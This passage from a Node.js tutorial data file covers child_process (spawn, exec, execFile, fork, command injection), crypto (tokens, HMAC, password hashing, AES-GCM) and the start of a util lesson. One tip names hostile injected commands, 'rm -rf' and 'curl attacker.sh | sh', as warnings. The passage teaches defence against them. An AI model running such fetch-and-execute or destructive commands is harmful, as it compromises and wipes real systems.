          p: '<table class="cmp-table"><tr><th>Function</th><th>Shell?</th><th>Output</th><th>Use for</th></tr><tr><td><code>spawn(cmd, args)</code></td><td>No (unless <code>shell: true</code>)</td><td>Streams</td><td><b>Default choice.</b> Long-running or large output: ffmpeg, builds, logs</td></tr><tr><td><code>execFile(file, args)</code></td><td>No</td><td>Buffered strings</td><td>Short commands with small output: <code>git rev-parse HEAD</code></td></tr><tr><td><code>exec(command)</code></td><td><b>Yes</b></td><td>Buffered strings</td><td>Trusted, fixed commands that need pipes/globs. Never user input</td></tr><tr><td><code>fork(modulePath)</code></td><td>No</td><td>Streams + IPC messages</td><td>Another Node.js script you control</td></tr></table><p>Each has a <code>*Sync</code> variant (<code>spawnSync</code>, <code>execFileSync</code>, <code>execSync</code>) that blocks the event loop — fine in build scripts and CLIs, never in servers.</p>',
        },
        {
          h: 'spawn: streams in, streams out',
          p: '<p><code>spawn</code> returns a <code>ChildProcess</code> immediately. Its <code>stdout</code>/<code>stderr</code> are Readable streams and <code>stdin</code> is a Writable — so output of any size flows through with constant memory. Listen for:</p><ul><li><code>\'error\'</code> — the process could <b>not be started</b> (e.g. <code>ENOENT</code>: command not found) or could not be killed.</li><li><code>\'exit\'</code> — the process ended (stdio may still have data buffered).</li><li><code>\'close\'</code> — the process ended <b>and</b> its stdio streams are closed. Usually what you want.</li></ul>',
          code: `const { spawn } = require('node:child_process');

const child = spawn('node', ['-e', 'console.log("line 1"); process.exit(3)']);

child.stdout.on('data', (chunk) => process.stdout.write('[out] ' + chunk));
child.stderr.on('data', (chunk) => process.stderr.write('[err] ' + chunk));
child.on('error', (err) => console.log('could not start:', err.code));
child.on('close', (code, signal) => console.log('exited with', code, signal));`,
          out: `[out] line 1
exited with 3 null`,
          tip: 'Arguments go in an <b>array</b>, one element per argument — no quoting or escaping needed, and spaces inside an argument are safe. Real example: <code>spawn(\'ffmpeg\', [\'-i\', input, \'-vf\', \'scale=640:-1\', output])</code>.',
        },
        {
          h: 'exec: convenient, buffered — and dangerous with input',
          p: '<p><code>exec(command)</code> runs a whole string through the shell (<code>/bin/sh</code> or <code>cmd.exe</code>), so pipes, <code>&amp;&amp;</code>, globs and env expansion work. It <b>buffers</b> all output in memory and gives it to you at the end; output beyond <code>maxBuffer</code> (1 MiB by default) kills the child and fails with <code>ERR_CHILD_PROCESS_STDIO_MAXBUFFER</code>.</p><p>The big danger: if any part of the string comes from a user, they can inject shell syntax. <code>;</code>, <code>&amp;&amp;</code>, <code>$(...)</code> and backticks all run extra commands with your app’s permissions.</p>',
          code: `import { exec } from 'node:child_process';
import { promisify } from 'node:util';
const execP = promisify(exec);

const { stdout } = await execP('echo "hello" | tr a-z A-Z');   // shell features work
console.log(stdout.trim());

// ❌ COMMAND INJECTION: imagine this came from a form field
const userInput = 'x; echo INJECTED';
const r = await execP(\`echo \${userInput}\`);
console.log(r.stdout.trim().split('\\n'));                      // a second command ran!`,
          lang: 'mjs',
          out: `HELLO
[ 'x', 'INJECTED' ]`,
          tip: 'Replace that last <code>echo</code> with <code>rm -rf</code> or <code>curl attacker.sh | sh</code> to see why this is critical. Fix: use <code>execFile</code>/<code>spawn</code> with an argument array, which never invokes a shell.',
        },
        {
          h: 'execFile and promisified helpers',
          p: '<p><code>execFile(file, args)</code> is <code>exec</code> without the shell: arguments are passed directly to the program, so injection via shell syntax is impossible. With <code>util.promisify</code> it resolves to <code>{ stdout, stderr }</code>, and a non-zero exit <b>rejects</b> with an error carrying <code>code</code>, <code>stdout</code> and <code>stderr</code>.</p>',
          code: `import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
const execFileP = promisify(execFile);

const { stdout } = await execFileP('node', ['-p', '6 * 7']);
console.log(stdout.trim());

try {
  await execFileP('node', ['-e', 'console.error("bad input"); process.exit(2)']);
} catch (err) {
  console.log(err.code, err.stderr.trim());      // exit code + captured stderr
}

try {
  await execFileP('definitely-not-a-cmd');
} catch (err) {
  console.log(err.code);                         // could not start at all
}`,
          lang: 'mjs',
          out: `42
2 bad input
ENOENT`,
          tip: 'On Windows, <code>.bat</code>/<code>.cmd</code> files need a shell, and since a 2024 security fix Node refuses to run them via <code>spawn</code>/<code>execFile</code> without <code>shell: true</code>. If you need it, validate the arguments strictly.',
        },
        {
          h: 'fork: another Node process with an IPC channel',
          p: '<p><code>fork(modulePath)</code> starts a new Node.js process running that file, with a built-in <b>IPC channel</b>: <code>child.send(msg)</code> / <code>process.on(\'message\')</code> in one direction, <code>process.send(msg)</code> / <code>child.on(\'message\')</code> in the other. Messages are serialized (JSON-like by default; <code>serialization: \'advanced\'</code> allows Maps, Dates, Buffers…). An open IPC channel keeps both processes alive — disconnect when done.</p>',
          code: `const { fork } = require('node:child_process');

if (process.argv[2] !== 'child') {
  // ── parent ──
  const worker = fork(__filename, ['child']);     // same file, child mode
  worker.on('message', (msg) => {
    console.log('parent got:', msg);
    worker.disconnect();                           // close IPC so the child can exit
  });
  worker.on('exit', (code) => console.log('worker exited with', code));
  worker.send({ task: 'sum', numbers: [1, 2, 3, 4] });
} else {
  // ── child ──
  process.on('message', (msg) => {
    const total = msg.numbers.reduce((a, b) => a + b, 0);
    process.send({ task: msg.task, total });
  });
}`,
          out: `parent got: { task: 'sum', total: 10 }
worker exited with 0`,
        },
        {
          h: 'stdio options: pipe, inherit, ignore',
          p: '<p>The <code>stdio</code> option decides where the child’s stdin/stdout/stderr go:</p><ul><li><code>\'pipe\'</code> (default) — you get streams in the parent (<code>child.stdout</code> etc.).</li><li><code>\'inherit\'</code> — the child writes straight to <b>your</b> terminal. Great for build tools: colours and progress bars just work.</li><li><code>\'ignore\'</code> — discard (like <code>/dev/null</code>).</li><li>An array sets each one: <code>[\'ignore\', \'pipe\', \'inherit\']</code>; add <code>\'ipc\'</code> for a message channel.</li></ul>',
          code: `import { spawn } from 'node:child_process';

// run "npm test" as if the user typed it, and pass on its exit code
const child = spawn('node', ['-p', '"inherited stdio"'], { stdio: 'inherit' });
child.on('close', (code) => {
  console.log('code', code);
  process.exitCode = code ?? 1;
});`,
          lang: 'mjs',
          out: `inherited stdio
code 0`,
          tip: 'Other useful options: <code>cwd</code> (working directory), <code>env</code> (replaces the environment — spread <code>process.env</code> to extend it), <code>timeout</code>, <code>signal</code>, and <code>shell</code>.',
        },
        {
          h: 'Killing children: exit codes vs signals',
          p: '<p><code>child.kill()</code> sends <code>SIGTERM</code> by default; <code>child.kill(\'SIGKILL\')</code> can’t be ignored. The <code>\'exit\'</code>/<code>\'close\'</code> handlers receive <code>(code, signal)</code>: a normal exit gives a code and <code>signal === null</code>; death by signal gives <code>code === null</code> and the signal name. You can also pass <code>timeout</code> or an <code>AbortSignal</code> to have Node kill the child for you.</p>',
          code: `import { spawn } from 'node:child_process';

const slow = spawn('sleep', ['30']);
slow.on('exit', (code, signal) => console.log('manual kill:', code, signal));
setTimeout(() => slow.kill(), 50);              // SIGTERM

const timed = spawn('sleep', ['30'], { timeout: 100 });   // auto-kill after 100 ms
timed.on('exit', (code, signal) => console.log('timeout:', code, signal));

const ac = new AbortController();
const aborted = spawn('sleep', ['30'], { signal: ac.signal });
aborted.on('error', (err) => console.log('abort:', err.name));   // AbortError is emitted
setTimeout(() => ac.abort(), 150);`,
          lang: 'mjs',
          out: `manual kill: null SIGTERM
timeout: null SIGTERM
abort: AbortError`,
          tip: 'When your app shuts down, kill the children you started. If a child ignores SIGTERM, follow up with SIGKILL after a grace period.',
        },
        {
          h: 'Detached processes: outliving the parent',
          p: '<p>By default, children are tied to the parent: the parent waits for them and they usually die with it (they share the terminal’s process group). For a background task that should keep running after your CLI exits, use <code>detached: true</code>, <code>stdio: \'ignore\'</code> (or redirect to a log file) and <code>child.unref()</code> so the parent doesn’t wait.</p>',
          code: `import { spawn } from 'node:child_process';
import { openSync } from 'node:fs';

const log = openSync('sync.log', 'a');
const child = spawn('node', ['sync-worker.js'], {
  detached: true,                 // own process group (POSIX) / own console (Windows)
  stdio: ['ignore', log, log],    // must not be tied to our pipes
});
child.unref();                    // parent can exit without waiting
console.log('started background sync, pid', child.pid);`,
          lang: 'mjs',
          tip: 'For real long-running services, prefer a process manager (systemd, Docker, Kubernetes, pm2) over hand-made daemons — they restart crashes and handle logs.',
        },
        {
          h: 'child_process or worker_threads?',
          p: '<table class="cmp-table"><tr><th></th><th>child_process</th><th>worker_threads</th></tr><tr><td>Runs</td><td>Any program (or Node via fork)</td><td>JavaScript only, inside the same process</td></tr><tr><td>Memory</td><td>Fully separate (~30+ MB per Node child)</td><td>Separate JS heaps, can share memory (<code>SharedArrayBuffer</code>)</td></tr><tr><td>Startup</td><td>Slower (new OS process)</td><td>Faster (new thread)</td></tr><tr><td>Messages</td><td>Serialized over a pipe</td><td>Structured clone; transferable ArrayBuffers (no copy)</td></tr><tr><td>Crash isolation</td><td>Strong — a crash can’t take down the parent</td><td>Weaker — same process</td></tr></table><p>Rule of thumb: <b>external programs</b> or strong isolation → child_process. <b>CPU-heavy JavaScript</b> (parsing, image math, hashing big files) → worker_threads.</p>',
        },
      ],
      gotchas: [
        'Never build an <code>exec()</code> command string from user input — that’s command injection. Use <code>execFile</code>/<code>spawn</code> with an argument array.',
        '<code>exec</code>/<code>execFile</code> buffer all output; beyond <code>maxBuffer</code> (1 MiB default) the child is killed with <code>ERR_CHILD_PROCESS_STDIO_MAXBUFFER</code>. Stream with <code>spawn</code> instead.',
        'A missing command fires the child’s <code>\'error\'</code> event (<code>ENOENT</code>), not <code>\'exit\'</code>. Without an <code>\'error\'</code> listener it crashes your process.',
        'If you don’t read a piped <code>stdout</code>, the OS pipe buffer fills and the child <b>blocks</b> forever. Consume it, or use <code>stdio: \'ignore\'</code>/<code>\'inherit\'</code>.',
        'Passing <code>env: { FOO: \'1\' }</code> replaces the whole environment — the child loses <code>PATH</code>. Use <code>env: { ...process.env, FOO: \'1\' }</code>.',
        'Exit code <code>null</code> means the child was killed by a signal — check the second argument.',
        'A forked child with an open IPC channel keeps both processes alive; call <code>disconnect()</code> when done.',
      ],
      tryit: [
        { task: 'Get the current git commit hash with <code>execFile</code> and print it, or print “not a git repo” if it fails.', sol: `import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
const run = promisify(execFile);

try {
  const { stdout } = await run('git', ['rev-parse', '--short', 'HEAD']);
  console.log('commit', stdout.trim());
} catch {
  console.log('not a git repo');
}`, lang: 'mjs' },
        { task: 'Write <code>runCommand(cmd, args)</code> that wraps <code>spawn</code> in a promise: resolve with collected stdout on exit code 0, reject with an error containing stderr otherwise.', sol: `import { spawn } from 'node:child_process';

function runCommand(cmd, args, opts = {}) {
  return new Promise((resolve, reject) => {
    const child = spawn(cmd, args, opts);
    let out = '', err = '';
    child.stdout.setEncoding('utf8').on('data', (c) => (out += c));
    child.stderr.setEncoding('utf8').on('data', (c) => (err += c));
    child.on('error', reject);
    child.on('close', (code, signal) => {
      if (code === 0) resolve(out);
      else reject(new Error(\`\${cmd} failed (\${code ?? signal}): \${err.trim()}\`));
    });
  });
}
console.log(await runCommand('node', ['-p', 'process.version']));`, lang: 'mjs' },
        { task: 'Fix this injection bug: <code>exec(`convert ${req.query.file} out.png`)</code>.', hint: 'Use an argument array, and also validate the file name.', sol: `import { execFile } from 'node:child_process';
import path from 'node:path';

function convert(userFile, cb) {
  const name = path.basename(userFile);                 // no directories
  if (!/^[\\w.-]+\\.(jpg|png)$/i.test(name)) return cb(new Error('bad file name'));
  execFile('convert', [path.join('/srv/uploads', name), 'out.png'], cb);  // no shell
}`, lang: 'mjs' },
        { task: 'Run <code>sleep 10</code> but give up after 1 second using the <code>timeout</code> option. Print the code and signal.', sol: `import { spawn } from 'node:child_process';
const child = spawn('sleep', ['10'], { timeout: 1000 });
child.on('exit', (code, signal) => console.log({ code, signal }));   // { code: null, signal: 'SIGTERM' }`, lang: 'mjs' },
      ],
      quiz: [
        { q: 'Which call is vulnerable to command injection if <code>name</code> comes from a user?', opts: ['execFile(\'grep\', [name, \'log.txt\'])', 'spawn(\'grep\', [name, \'log.txt\'])', 'exec(`grep ${name} log.txt`)', 'All are equally safe'], a: 2, why: 'exec runs the string through a shell, so ;, &&, $() etc. in name become commands. The array forms pass name as one literal argument.' },
        { q: 'You need to transcode a 2 GB video with ffmpeg and show progress. Which is best?', opts: ['exec', 'execSync', 'spawn', 'fork'], a: 2, why: 'spawn streams output with constant memory; exec buffers everything and would hit maxBuffer; execSync blocks the event loop; fork is only for Node scripts.' },
        { q: 'A child’s <code>\'exit\'</code> handler receives <code>(null, \'SIGKILL\')</code>. What happened?', opts: ['It exited with code 0', 'It was killed by a signal', 'It could not be started', 'It is still running'], a: 1, why: 'code is null when the process was terminated by a signal; the second argument names the signal.' },
        { q: 'What does <code>fork()</code> give you that <code>spawn(\'node\', [file])</code> doesn’t by default?', opts: ['A shell', 'An IPC channel for process.send() messages', 'Shared memory', 'Faster startup'], a: 1, why: 'fork sets up an IPC channel automatically so parent and child can exchange messages.' },
        { q: '<code>spawn(\'not-installed\')</code> — what tells you the command doesn’t exist?', opts: ['\'exit\' with code 127', 'An \'error\' event with code ENOENT', 'stderr output', 'spawn() throws synchronously'], a: 1, why: 'Failing to start is reported via the \'error\' event (ENOENT). Code 127 is what a shell would return, but spawn uses no shell.' },
        { q: 'You need to hash thousands of large strings in JavaScript without blocking the event loop. Best tool?', opts: ['exec', 'fork per string', 'worker_threads', 'spawn a shell'], a: 2, why: 'CPU-heavy JavaScript is the job of worker_threads: lighter than processes and can transfer data without copying.' },
      ],
      keywords: ['spawn', 'exec', 'execFile', 'fork', 'IPC', 'stdio', 'maxBuffer', 'command injection', 'SIGTERM', 'detached', 'unref', 'worker_threads'],
      docs: [
        ['Child process — Node.js docs', 'https://nodejs.org/api/child_process.html'],
        ['child_process.spawn()', 'https://nodejs.org/api/child_process.html#child_processspawncommand-args-options'],
        ['OWASP: Command Injection', 'https://owasp.org/www-community/attacks/Command_Injection'],
      ],
      related: ['worker-threads', 'process-env', 'streams', 'security', 'cluster'],
    },

    // ───────────────────────────── crypto ─────────────────────────────

    {
      id: 'crypto',
      stage: 'core',
      level: 2,
      e: '🔐',
      title: 'crypto — random IDs, hashes, HMACs, passwords and encryption',
      one: '<code>node:crypto</code> gives you secure randomness, hashes, HMAC signatures, password hashing and authenticated encryption — use these well-tested building blocks instead of inventing your own.',
      why: 'Security bugs here are silent until they are catastrophic: reset tokens made with <code>Math.random()</code> that can be predicted, passwords stored as plain SHA-256 that are cracked in hours after a leak, webhook signatures compared with <code>===</code> (a timing leak), or AES used without authentication so attackers can flip bits. The right API is almost always one function call away.',
      analogy: { e: '🔏', t: 'A <b>hash</b> is a fingerprint: same input, same print, and you can’t rebuild the person from it. An <b>HMAC</b> is a wax seal only someone with your signet ring can make. <b>Encryption</b> is a locked box; <b>authenticated</b> encryption (GCM) is a locked box with a tamper-evident seal.' },
      sections: [
        {
          h: 'Secure randomness: randomUUID, randomBytes, randomInt',
          p: '<p><code>Math.random()</code> is <b>not</b> cryptographically secure — its output can be predicted. For anything an attacker would like to guess (session IDs, reset tokens, API keys, invite codes) use the crypto module:</p><ul><li><code>crypto.randomUUID()</code> — a random v4 UUID, also available as the global <code>crypto.randomUUID()</code>.</li><li><code>crypto.randomBytes(n)</code> — <code>n</code> random bytes; encode as hex or base64url for a token.</li><li><code>crypto.randomInt(min, max)</code> — an unbiased integer in <code>[min, max)</code>. (Don’t use <code>bytes[0] % 6</code> — modulo bias.)</li></ul>',
          code: `const { randomUUID, randomBytes, randomInt } = require('node:crypto');

const id = randomUUID();                              // e.g. '3b241101-e2bb-4255-8caf-4136c566a962'
console.log(id.length, id[14]);                       // 36 chars, version digit '4'

const resetToken = randomBytes(32).toString('base64url');   // 256 bits of entropy
console.log(resetToken.length);

const dice = randomInt(1, 7);                         // 1..6, unbiased
console.log(dice >= 1 && dice <= 6);`,
          out: `36 4
43
true`,
        },
        {
          h: 'Hashing with createHash',
          p: '<p>A <b>hash</b> maps any input to a fixed-size digest. The same input always gives the same digest, and tiny changes give a completely different one. Use <b>SHA-256</b> (or SHA-512 / SHA-3) for checksums, cache keys, content addressing and deduplication. MD5 and SHA-1 are broken for security — OK only for non-security uses like ETags.</p>',
          code: `const { createHash } = require('node:crypto');

console.log(createHash('sha256').update('hello').digest('hex'));

// update() can be called many times — same result as one big input
console.log(createHash('sha256').update('hel').update('lo').digest('hex').slice(0, 16));

console.log(createHash('sha256').update('hello').digest('base64'));`,
          out: `2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824
2cf24dba5fb0a30e
LPJNul+wow4m6DsqxbninhsWHlwfp0JecwQzYpOLmCQ=`,
          tip: '<code>createHash</code> objects are Transform streams: <code>await pipeline(createReadStream(file), hash)</code> then <code>hash.digest(\'hex\')</code> checksums a huge file with constant memory. For small inputs, newer Node versions also have the one-shot <code>crypto.hash(\'sha256\', data)</code>.',
        },
        {
          h: 'HMAC: verifying webhook signatures',
          p: '<p>A plain hash proves nothing about <b>who</b> made a message — anyone can compute SHA-256. An <b>HMAC</b> mixes in a secret key, so only someone with the key can produce the right signature. That’s how Stripe, GitHub, Slack and others sign webhooks: they send <code>HMAC(secret, rawBody)</code> in a header, and you recompute and compare.</p><p>Two rules: compute it over the <b>raw body bytes</b> (not re-serialized JSON), and compare with <code>crypto.timingSafeEqual</code>. A normal <code>===</code> stops at the first different character, and the timing difference can leak the correct signature.</p>',
          code: `import { createHmac, timingSafeEqual } from 'node:crypto';

const SECRET = 'whsec_test_123';          // shared with the webhook sender

function sign(rawBody) {
  return createHmac('sha256', SECRET).update(rawBody).digest('hex');
}

function verify(rawBody, signatureHeader) {
  const expected = Buffer.from(sign(rawBody), 'hex');
  const received = Buffer.from(signatureHeader ?? '', 'hex');
  // timingSafeEqual throws if the lengths differ, so check first
  return received.length === expected.length && timingSafeEqual(received, expected);
}

const body = '{"event":"invoice.paid","id":"evt_1"}';
const header = sign(body);                 // what the sender puts in the header

console.log(verify(body, header));
console.log(verify(body.replace('paid', 'void'), header));   // tampered body
console.log(verify(body, 'deadbeef'));                       // wrong length`,
          lang: 'mjs',
          out: `true
false
false`,
          tip: 'Real providers also sign a <b>timestamp</b> and you should reject old ones (e.g. older than 5 minutes) to stop replay attacks. Use the provider’s SDK when there is one.',
        },
        {
          h: 'Password hashing: scrypt (built in), argon2, bcrypt',
          p: '<p>Never store passwords as plain SHA-256: it is designed to be <b>fast</b>, so leaked hashes can be guessed billions of times per second on GPUs. Password hashes must be <b>slow</b>, <b>memory-hard</b> and <b>salted</b> (a random value per user, so identical passwords produce different hashes).</p><ul><li><b>scrypt</b> — built into Node (<code>crypto.scrypt</code>). Runs on the libuv thread pool, so it doesn’t block the event loop.</li><li><b>Argon2id</b> — the current OWASP first choice. Use the <code>argon2</code> npm package (recent Node 24 releases also added an experimental <code>crypto.argon2()</code>).</li><li><b>bcrypt</b> — older but still acceptable; <code>bcrypt</code> or <code>bcryptjs</code> packages. Only the first 72 bytes of the password count.</li></ul>',
          code: `import { scrypt, randomBytes, timingSafeEqual } from 'node:crypto';
import { promisify } from 'node:util';
const scryptAsync = promisify(scrypt);

const KEYLEN = 64;

async function hashPassword(password) {
  const salt = randomBytes(16);                              // unique per user
  const key = await scryptAsync(password, salt, KEYLEN);
  return \`scrypt$\${salt.toString('hex')}$\${key.toString('hex')}\`;   // store all parts together
}

async function verifyPassword(password, stored) {
  const [, saltHex, keyHex] = stored.split('$');
  const key = await scryptAsync(password, Buffer.from(saltHex, 'hex'), KEYLEN);
  return timingSafeEqual(key, Buffer.from(keyHex, 'hex'));
}

const stored = await hashPassword('correct horse battery staple');
console.log(stored.startsWith('scrypt$'));
console.log(await verifyPassword('correct horse battery staple', stored));
console.log(await verifyPassword('Tr0ub4dor&3', stored));`,
          lang: 'mjs',
          out: `true
true
false`,
          tip: 'scrypt’s cost can be tuned with <code>{ N, r, p }</code> options (defaults: N=16384, r=8, p=1). Store the parameters with the hash so you can raise them later and rehash on next login.',
        },
        {
          h: 'Symmetric encryption: AES-256-GCM',
          p: '<p>When you must <b>get the data back</b> (API tokens for third-party services, personal data at rest), encrypt it. Use <b>AES-256-GCM</b>: it encrypts <i>and</i> authenticates, so any tampering is detected on decrypt. You need three things:</p><ul><li>a 32-byte <b>key</b> from a secret manager or KMS (not hard-coded);</li><li>a fresh random 12-byte <b>IV</b> (nonce) for <b>every</b> message — reusing one with the same key breaks GCM completely;</li><li>the 16-byte <b>auth tag</b> produced at the end, stored with the ciphertext.</li></ul>',
          code: `import { createCipheriv, createDecipheriv, randomBytes } from 'node:crypto';

const key = randomBytes(32);              // in real life: load from a secret manager

function encrypt(plaintext) {
  const iv = randomBytes(12);             // NEVER reuse an IV with the same key
  const cipher = createCipheriv('aes-256-gcm', key, iv);
  const data = Buffer.concat([cipher.update(plaintext, 'utf8'), cipher.final()]);
  const tag = cipher.getAuthTag();        // 16 bytes proving integrity
  return Buffer.concat([iv, tag, data]).toString('base64');   // store iv + tag + data
}

function decrypt(b64) {
  const raw = Buffer.from(b64, 'base64');
  const iv = raw.subarray(0, 12), tag = raw.subarray(12, 28), data = raw.subarray(28);
  const decipher = createDecipheriv('aes-256-gcm', key, iv);
  decipher.setAuthTag(tag);
  return Buffer.concat([decipher.update(data), decipher.final()]).toString('utf8');  // final() throws if tampered
}

const token = encrypt('IBAN DE89 3704 0044 0532 0130 00');
console.log(decrypt(token));

const bytes = Buffer.from(token, 'base64');
bytes[bytes.length - 1] ^= 1;             // flip one bit of the ciphertext
try { decrypt(bytes.toString('base64')); } catch (e) { console.log(e.message); }`,
          lang: 'mjs',
          out: `IBAN DE89 3704 0044 0532 0130 00
Unsupported state or unable to authenticate data`,
        },
        {
          h: 'Web Crypto: crypto.subtle',
          p: '<p>Node also implements the browser-standard <b>Web Crypto API</b> on the global <code>crypto</code> object (<code>crypto.subtle</code>, <code>crypto.getRandomValues</code>, <code>crypto.randomUUID</code>). It is promise-based and works the same in browsers, Deno, Bun and edge runtimes — a good choice for code shared across them. The <code>node:crypto</code> API has more algorithms and streaming support.</p>',
          code: `// no import needed: globalThis.crypto
const data = new TextEncoder().encode('hello');
const digest = await crypto.subtle.digest('SHA-256', data);
console.log(Buffer.from(digest).toString('hex'));`,
          lang: 'mjs',
          out: `2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824`,
        },
        {
          h: 'Never roll your own crypto',
          p: '<p>Crypto code that “works” in tests can still be completely insecure. Stick to these rules:</p><ul><li>Use high-level, vetted constructions: AES-GCM (or ChaCha20-Poly1305), HMAC-SHA256, Argon2id/scrypt, Ed25519 signatures. No custom XOR “encryption”, no home-made hashing schemes.</li><li>Don’t confuse the tools: <b>hash</b> ≠ <b>password hash</b> ≠ <b>encryption</b>. Base64 is <b>encoding</b>, not encryption.</li><li>Keep keys out of source code and logs; load them from a secret manager or env and rotate them.</li><li>Compare secrets with <code>timingSafeEqual</code>.</li><li>For JWTs, TLS, OAuth and similar protocols, use maintained libraries (<code>jose</code>, Node’s <code>tls</code>), not your own implementation.</li></ul>',
        },
      ],
      gotchas: [
        '<code>Math.random()</code> is predictable. Tokens, IDs and codes that matter must use <code>randomBytes</code>, <code>randomUUID</code> or <code>randomInt</code>.',
        'A fast hash (SHA-256, MD5) is the wrong tool for passwords. Use Argon2id, scrypt or bcrypt with a per-user salt.',
        'Comparing signatures with <code>===</code> leaks timing information. Use <code>crypto.timingSafeEqual</code> — and check lengths first, because it throws on different lengths.',
        'Reusing an IV/nonce with the same AES-GCM key destroys its security. Generate a new random 12-byte IV for every encryption.',
        'Verify webhook HMACs over the <b>raw</b> request body. If a JSON body parser re-serializes the data first, the bytes differ and the signature check fails (or you’re tempted to disable it).',
        'Base64 is not encryption — anyone can decode it.',
        '<code>crypto.scrypt</code>/<code>pbkdf2</code> run on the libuv thread pool (4 threads by default). Many concurrent logins can queue behind each other — see the thread pool lesson.',
      ],
      tryit: [
        { task: 'Generate a URL-safe password-reset token, and store only its SHA-256 hash (so a database leak doesn’t reveal valid tokens). Show how you would check a token from a link.', sol: `const { randomBytes, createHash, timingSafeEqual } = require('node:crypto');

const token = randomBytes(32).toString('base64url');            // send this in the email
const stored = createHash('sha256').update(token).digest();      // save this in the DB

function check(fromLink) {
  const h = createHash('sha256').update(fromLink).digest();
  return timingSafeEqual(h, stored);
}
console.log(check(token), check('guess'));` },
        { task: 'Compute the SHA-256 checksum of a large file using streams, so memory stays constant.', sol: `import { createReadStream } from 'node:fs';
import { createHash } from 'node:crypto';
import { pipeline } from 'node:stream/promises';

const hash = createHash('sha256');
await pipeline(createReadStream(process.argv[2]), hash);
console.log(hash.digest('hex'));`, lang: 'mjs' },
        { task: 'Write <code>verifyGithubSignature(rawBody, header, secret)</code> for GitHub’s <code>X-Hub-Signature-256</code> header, which looks like <code>sha256=&lt;hex&gt;</code>.', sol: `const { createHmac, timingSafeEqual } = require('node:crypto');

function verifyGithubSignature(rawBody, header = '', secret) {
  const expected = Buffer.from('sha256=' + createHmac('sha256', secret).update(rawBody).digest('hex'));
  const received = Buffer.from(header);
  return expected.length === received.length && timingSafeEqual(expected, received);
}` },
        { task: 'Encrypt a JSON object with AES-256-GCM using a key from <code>process.env.DATA_KEY</code> (64 hex chars), and decrypt it again.', hint: '<code>Buffer.from(process.env.DATA_KEY, \'hex\')</code> gives the 32-byte key.', sol: `const { createCipheriv, createDecipheriv, randomBytes } = require('node:crypto');
const key = Buffer.from(process.env.DATA_KEY ?? randomBytes(32).toString('hex'), 'hex');

function seal(obj) {
  const iv = randomBytes(12);
  const c = createCipheriv('aes-256-gcm', key, iv);
  const data = Buffer.concat([c.update(JSON.stringify(obj)), c.final()]);
  return [iv, c.getAuthTag(), data].map((b) => b.toString('base64url')).join('.');
}
function open(sealed) {
  const [iv, tag, data] = sealed.split('.').map((s) => Buffer.from(s, 'base64url'));
  const d = createDecipheriv('aes-256-gcm', key, iv);
  d.setAuthTag(tag);
  return JSON.parse(Buffer.concat([d.update(data), d.final()]).toString());
}
console.log(open(seal({ userId: 7, plan: 'pro' })));` },
      ],
      quiz: [
        { q: 'Which is appropriate for generating a session ID?', opts: ['Math.random().toString(36)', 'Date.now().toString()', 'crypto.randomBytes(32).toString(\'base64url\')', 'createHash(\'md5\').update(username)'], a: 2, why: 'Session IDs must be unpredictable; only a CSPRNG like randomBytes provides that. The others are guessable.' },
        { q: 'Why not store passwords as <code>sha256(password)</code>?', opts: ['SHA-256 is broken', 'It is too slow', 'It is fast and unsalted, so leaked hashes can be brute-forced and matched across users', 'It produces too long a string'], a: 2, why: 'General-purpose hashes are designed to be fast. Password hashes (Argon2id, scrypt, bcrypt) are deliberately slow, memory-hard and salted.' },
        { q: 'Why use <code>timingSafeEqual</code> to compare HMAC signatures?', opts: ['It is faster than ===', 'Its run time doesn’t depend on where the inputs differ, so it leaks nothing via timing', 'It decodes hex automatically', 'It also checks the timestamp'], a: 1, why: 'A normal comparison returns at the first mismatching byte; measuring that lets an attacker discover the signature byte by byte.' },
        { q: 'What is the purpose of the auth tag in AES-GCM?', opts: ['It stores the key', 'It lets decryption detect any modification of the ciphertext', 'It compresses the data', 'It replaces the IV'], a: 1, why: 'GCM is authenticated encryption; the tag is checked in decipher.final(), which throws if anything was altered.' },
        { q: 'What happens if you reuse the same IV with the same key in AES-GCM?', opts: ['Nothing — IVs are optional', 'Encryption is just slightly slower', 'Confidentiality and authenticity can be broken', 'Decryption always fails'], a: 2, why: 'Nonce reuse in GCM leaks the XOR of plaintexts and allows forging authentication tags. Use a fresh random IV each time.' },
        { q: 'A webhook’s signature check fails even with the right secret. Your Express app uses <code>express.json()</code> and you hash <code>JSON.stringify(req.body)</code>. Most likely cause?', opts: ['The secret is base64', 'Re-serialized JSON differs from the raw bytes the sender signed', 'HMAC only works with GET requests', 'SHA-256 is non-deterministic'], a: 1, why: 'Key order, whitespace and escaping can differ after parse/stringify. Verify against the raw body Buffer.' },
      ],
      keywords: ['CSPRNG', 'randomUUID', 'randomBytes', 'SHA-256', 'HMAC', 'timingSafeEqual', 'salt', 'scrypt', 'Argon2id', 'AES-256-GCM', 'IV / nonce', 'auth tag', 'Web Crypto'],
      docs: [
        ['Crypto — Node.js docs', 'https://nodejs.org/api/crypto.html'],
        ['Web Crypto API — Node.js docs', 'https://nodejs.org/api/webcrypto.html'],
        ['OWASP Password Storage Cheat Sheet', 'https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html'],
        ['MDN: SubtleCrypto', 'https://developer.mozilla.org/en-US/docs/Web/API/SubtleCrypto'],
      ],
      related: ['security', 'auth', 'buffers', 'libuv-threadpool'],
    },

    // ───────────────────────────── util-misc ─────────────────────────────

    {
      id: 'util-misc',
      stage: 'core',
      level: 1,
      e: '🧩',
      title: 'util & friends — the rest of the standard library',
      one: 'A tour of the smaller built-ins you’ll reach for constantly: <code>util</code> (promisify, inspect, types, styleText), <code>os</code>, <code>readline</code>, <code>zlib</code>, <code>assert</code>, <code>node:sqlite</code> — and a map of everything else.',
      why: 'Many npm dependencies exist only because people don’t know Node already ships the feature: argument parsing, coloured terminal output, deep equality, gzip, interactive prompts, even an embedded SQL database. Every dependency you avoid is one less thing to audit, update and debug.',
      analogy: { e: '🧰', t: 'The big modules (fs, http, streams) are the power tools. <code>util</code>, <code>os</code>, <code>zlib</code> and friends are the drawer of small hand tools — screwdrivers, a tape measure, pliers. You don’t notice them until you need one, and then you’re glad you didn’t have to go to the hardware store (npm).' },
      sections: [
        {
          h: 'util.promisify: callbacks → promises',
